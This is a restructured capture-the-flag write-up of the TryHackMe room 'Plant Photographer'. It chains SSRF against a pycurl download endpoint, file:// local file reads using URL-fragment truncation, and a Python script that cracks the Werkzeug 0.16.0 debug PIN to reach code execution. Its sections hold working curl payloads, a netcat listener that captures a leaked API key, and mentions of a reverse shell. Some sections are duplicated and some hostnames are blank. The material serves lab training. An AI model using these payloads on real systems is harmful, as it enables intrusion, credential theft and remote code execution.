# Plant Photographer

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-432BE9EF6AFFFA77`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/plant-photographer.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/plant-photographer.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Jay built a Flask portfolio for plant photography. The application exposes a document download feature, an admin panel restricted to localhost, and a Werkzeug debug console protected by a PIN. Objectives: Recover the leaked API key Access the admin-only content Achieve RCE and read the final flag file

## Concept

Jay built a Flask portfolio for plant photography. The application exposes a document download feature, an admin panel restricted to localhost, and a Werkzeug debug console protected by a PIN. Objectives: Recover the leaked API key Access the admin-only content Achieve RCE and read the final flag file

## Objective

Reproduce the documented solution for Plant Photographer and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap
- Directory enumeration
- Directory enumeration (command 2)
- Initial access — SSRF header leak (Question 1)

## Tools

nmap, gobuster, feroxbuster, curl, netcat, python, strings, file, docker

## Phases

### analysis: Nmap

Typical results include HTTP on port 80 serving the Flask application.

```bash
nmap -sC -sV
```

### enumeration: Directory enumeration

Gobuster (or Feroxbuster) discovers hidden routes on the web server: The download endpoint builds requests like: The presence of a user-controlled server parameter immediately suggests Server-Side Request Forgery (SSRF) as a primary attack vector.

```bash
feroxbuster -u http:///
```

### enumeration: Directory enumeration (command 2)

Gobuster (or Feroxbuster) discovers hidden routes on the web server: The download endpoint builds requests like: The presence of a user-controlled server parameter immediately suggests Server-Side Request Forgery (SSRF) as a primary attack vector.

```bash
/download?server=secure-file-storage.com:8087&id=75482342
```

### exploitation: Initial access — SSRF header leak (Question 1)

The /download endpoint uses pycurl: Method A — Netcat listener Start a listener on your attack machine: Trigger the application to connect back: The ? before &id=1 is important: pycurl treats it as the end of the URL, while Flask still parses id=1. The incoming request exposes the X-API-KEY header. Method B — LFI of app.py Submit the recovered API key on TryHackMe.

```python
crl.setopt(crl.URL, server + '/public-docs-k057230990384293/' + filename)
crl.setopt(crl.HTTPHEADER, ['X-API-KEY: '])
```

### exploitation: Initial access — SSRF header leak (Question 1) (command 2)

The /download endpoint uses pycurl: Method A — Netcat listener Start a listener on your attack machine: Trigger the application to connect back: The ? before &id=1 is important: pycurl treats it as the end of the URL, while Flask still parses id=1. The incoming request exposes the X-API-KEY header. Method B — LFI of app.py Submit the recovered API key on TryHackMe.

```bash
nc -lvnp 8080
```

### exploitation: Initial access — SSRF header leak (Question 1) (command 3)

The /download endpoint uses pycurl: Method A — Netcat listener Start a listener on your attack machine: Trigger the application to connect back: The ? before &id=1 is important: pycurl treats it as the end of the URL, while Flask still parses id=1. The incoming request exposes the X-API-KEY header. Method B — LFI of app.py Submit the recovered API key on TryHackMe.

```bash
curl "http:///download?server=http://:8080?&id=1"
```

### analysis: Admin section (Question 2)

Because /admin is localhost-only, SSRF to the internal service is required: Alternatively, read the PDF directly via LFI: Submit the flag found inside the PDF on TryHackMe.

```bash
curl -s "http:///download?server=http://127.0.0.1:8087/admin%23&id=1" -o flag.pdf
strings flag.pdf
```

### analysis: Admin section (Question 2) (command 2)

Because /admin is localhost-only, SSRF to the internal service is required: Alternatively, read the PDF directly via LFI: Submit the flag found inside the PDF on TryHackMe.

```bash
curl -s "http:///download?server=file:///usr/src/app/private-docs/flag.pdf%23&id=1" -o flag.pdf
```

### analysis: LFI via `file://` and URL fragments

pycurl always appends /public-docs-k057230990384293/{id}.pdf to the URL. A URL fragment (%23 = #) truncates the path so arbitrary local files can be read: Useful reads for PIN cracking and further exploitation:

```bash
file:///etc/passwd%23&id=1
→ pycurl reads file:///etc/passwd
```

### analysis: LFI via `file://` and URL fragments (command 2)

pycurl always appends /public-docs-k057230990384293/{id}.pdf to the URL. A URL fragment (%23 = #) truncates the path so arbitrary local files can be read: Useful reads for PIN cracking and further exploitation:

```bash
curl "http:///download?server=file:///etc/passwd%23&id=1"
curl "http:///download?server=file:///usr/src/app/app.py%23&id=1"
curl "http:///download?server=file:///sys/class/net/eth0/address%23&id=1"
curl "http:///download?server=file:///proc/self/cgroup%23&id=1"
```

### analysis: Crack Werkzeug 0.16.0 PIN

Version 0.16.0 uses MD5 (not SHA1 like newer releases). Public PIN components: username: root modname: flask.app appname: Flask filepath: /usr/local/lib/python3.10/site-packages/flask/app.py Private components (unique per deployment): MAC address of eth0 (decimal) machine-id from /proc/self/cgroup (Docker container ID after the last /) Reference script (adapt MAC and cgroup values to your instance): Open http:///console, enter the PIN, and execute Python in the debugger.

```python
import hashlib

probably_public_bits = [
    "root",
    "flask.app",
    "Flask",
    "/usr/local/lib/python3.10/site-packages/flask/app.py",
]

private_bits = [
    str(int("XX:XX:XX:XX:XX:XX".replace(":", ""), 16)),  # your MAC
    "",                        # from /proc/self/cgroup
]

h = hashlib.md5()
for bit in probably_public_bits + private_bits:
    if bit:
        h.update(bit.encode())
h.update(b"cookiesalt")
h.update(b"pinsalt")
num = f"{int(h.hexdigest(), 16):09d}"[:9]
pin = "-".join([num[:3], num[3:6], num[6:]])
print("PIN:", pin)
```

### flag_recovery: Read the final flag

Or establish a reverse shell from the console for interactive access.

```python
import os
print(os.popen('ls /usr/src/app').read())
print(open('/usr/src/app/flag-982374827648721338.txt').read())
```

## Lessons Learned

- This room chains SSRF, LFI, and debug-console abuse into a full RCE path — a realistic reminder to never expose Werkzeug in production.

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/plant-photographer.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/plant-photographer.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
